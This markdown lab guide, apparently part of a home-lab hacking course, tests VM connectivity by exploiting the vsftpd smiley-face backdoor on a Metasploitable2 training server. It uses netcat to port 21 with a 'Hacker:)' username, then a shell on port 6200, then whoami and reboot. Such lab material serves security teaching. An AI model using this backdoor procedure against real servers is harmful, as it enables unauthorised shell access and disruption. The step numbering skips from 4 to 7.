# Connection Test
Now that everything is installed, we can test and make sure that everything works together, and the hacking can begin. We will do this by taking advantage of a back door on the metasploitable2 server.

Performing the following steps will exploit the backdoor vulnerability:
1. Start the following VMs
  - Kali
  - pfSense
  - Metasploitable2 (MSL2)
2. Within the Kali VM, go into Firefox and pull up the MSL2 server by typing:
https://<MSL2_VM_IP_ADDRESS>
3. Open a terminal and run the following command:
``` 
sudo netdiscover
```
A table like the following should appear within 2 interface results
```
 Currently scanning: Finished!   |   Screen View: Unique Hosts              
                                                                            
 255 Captured ARP Req/Rep packets, from 2 hosts.   Total size: 15300        
 _____________________________________________________________________________________
   IP                     At MAC Address           Count  Len   MAC Vendor / Hostname      
 -------------------------------------------------------------------------------------
 <PFSENSE_IP>              <PFSENSE_MAC>           254   15240  PCS Systemtechnik GmbH   
 <MSL2_IP>                 <MSL2_MAC>                1      60  PCS Systemtechnik GmbH 
```

4. We will use netcat in order to exploit through MSL2's back door. Do so through the following command:
```
nc <MSL2_VM_IP_ADDRESS> 21
user Hacker:)
pass invalid
```
This will activate access to the shell of MSL2's server over port 21 for FTP. 

7. Connect to the server shell over port 6200 by opening another terminal window, and typing the following command:
```
nc -v <MSL2_VM_IP_ADDRESS> 6200
```
After you connect, it may seem that the interface isn't responsive. Type the **ls** command to view the current directory to verify connectivity. 
8. To see if you have true access, run basic linux commands like the following to view the user and restart the server: 
```
whoami
reboot
```
The MSL2 VM should restart and return to the sign-in page. Now that everything is connected and the VMs work with each other, the hacking shall commence. Move on to the next part [here](../Part-1/ARP-Spoofing/Arp-Spoof.md).
